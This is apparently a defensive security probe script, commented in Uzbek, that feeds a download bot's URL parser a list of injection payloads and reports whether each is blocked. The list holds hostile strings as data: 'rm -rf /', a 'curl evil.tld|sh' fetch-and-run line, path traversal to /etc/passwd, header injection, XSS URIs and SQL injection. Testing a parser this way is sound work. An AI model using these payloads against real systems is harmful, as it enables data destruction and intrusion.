"""Havola tahlilchisiga qarshi in'ektsiya payload'larini sinaydi.

Bu — o'z botimizni sinash uchun (defensive). Har bir payload bizning
haqiqiy `parse()` funksiyamizdan o'tkaziladi:

* REJECTED — parser rad etdi (himoya ishladi) ✅
* NEUTRALISED — qabul qildi, lekin media_id da xavfli belgi qolmadi ✅
* LEAKED — xavfli belgi media_id ga o'tdi ❌ (bu bo'lmasligi kerak)

Ishga tushirish:

    python scripts/security_probe.py
"""

from __future__ import annotations

from app.modules.download.infrastructure.url_parser import parse
from app.shared.core.errors import UnsupportedUrlError

# Har toifa: (nom, [payloadlar]).
SAMPLES: dict[str, list[str]] = {
    "Buyruq in'ektsiyasi (command injection)": [
        "https://www.youtube.com/watch?v=$(rm -rf /)",
        "https://www.youtube.com/watch?v=`rm -rf /`",
        "https://www.youtube.com/watch?v=a;rm -rf /",
        "https://www.youtube.com/watch?v=a && rm -rf /",
        "https://www.youtube.com/watch?v=a|whoami",
        "https://www.youtube.com/watch?v=$(curl evil.tld|sh)",
    ],
    "Argument in'ektsiyasi (ffmpeg/yt-dlp bayroqlari)": [
        "https://www.youtube.com/watch?v=--exec=rm",
        "https://www.youtube.com/watch?v=-o/etc/passwd",
        "https://www.youtube.com/watch?v=--config-location",
    ],
    "Yo'ldan chiqish (path traversal)": [
        "https://www.youtube.com/watch?v=../../../etc/passwd",
        "https://www.instagram.com/reel/..%2f..%2fetc%2fpasswd/",
        "https://www.youtube.com/watch?v=....//....//etc",
    ],
    "Boshqaruv belgilari (null bayt, satr ko'chirish)": [
        "https://www.youtube.com/watch?v=abc\x00evil",
        "https://www.youtube.com/watch?v=abc\nHost: evil.tld",
        "https://www.youtube.com/watch?v=abc\r\nSet-Cookie: x",
    ],
    "Sxema in'ektsiyasi (XSS / lokal fayl)": [
        "javascript:alert(document.cookie)",
        "data:text/html,<script>alert(1)</script>",
        "file:///etc/passwd",
        "file:///proc/self/environ",
    ],
    "Host soxtalashtirish (domen aldash)": [
        "https://youtube.com.evil.tld/watch?v=abc",
        "https://youtube.com@evil.tld/watch?v=abc",
        "https://evil.tld/youtube.com/watch?v=abc",
        "https://evil.tld#youtube.com/watch?v=abc",
    ],
    "Gomograf (lotinga o'xshash kirill)": [
        "https://youtub\u0435.com/watch?v=abc",  # oxirgi harf kirillcha
        "https://\u0430pple.com/watch?v=abc",
    ],
    "Resurs tugatish (DoS urinishi)": [
        "https://www.youtube.com/watch?v=" + "a" * 5000,
        "https://www.instagram.com/" + "a/" * 2000,
    ],
    "SQL-ga o'xshash (baza in'ektsiyasi)": [
        "https://www.youtube.com/watch?v='; DROP TABLE users;--",
        "https://www.youtube.com/watch?v=1' OR '1'='1",
    ],
}

DANGEROUS = set(";|&`$<>(){}[]'\"\\ \n\r\t")


def classify(payload: str) -> tuple[str, str]:
    """Payload'ni sinab, natija va tafsilotni qaytaradi."""
    try:
        result = parse(payload)
    except UnsupportedUrlError as exc:
        return "REJECTED", str(exc.detail or exc)[:60]

    leaked = DANGEROUS & set(result.media_id)
    if leaked:
        return "LEAKED", f"media_id={result.media_id!r} xavfli belgi: {leaked}"
    return "NEUTRALISED", f"media_id={result.media_id!r}"


def main() -> int:
    total = rejected = neutralised = leaked = 0
    icon = {"REJECTED": "✅", "NEUTRALISED": "✅", "LEAKED": "❌"}

    for category, payloads in SAMPLES.items():
        print(f"\n\033[1m{category}\033[0m")
        for payload in payloads:
            verdict, detail = classify(payload)
            total += 1
            rejected += verdict == "REJECTED"
            neutralised += verdict == "NEUTRALISED"
            leaked += verdict == "LEAKED"
            shown = payload if len(payload) <= 55 else payload[:52] + "..."
            shown = shown.replace("\x00", "\\x00").replace("\n", "\\n").replace("\r", "\\r")
            print(f"  {icon[verdict]} {verdict:11} {shown}")
            if verdict == "LEAKED":
                print(f"      \033[31m{detail}\033[0m")

    print(f"\n{'=' * 60}")
    print(
        f"Jami: {total} · rad etildi: {rejected} · "
        f"zararsizlantirildi: {neutralised} · SIZIB CHIQDI: {leaked}"
    )
    if leaked:
        print("\033[31m❌ ZAIFLIK: yuqoridagi payload'lar media_id ga o'tdi!\033[0m")
        return 1
    print("\033[32m✅ Barcha payload'lar to'sildi — himoya ishlayapti.\033[0m")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
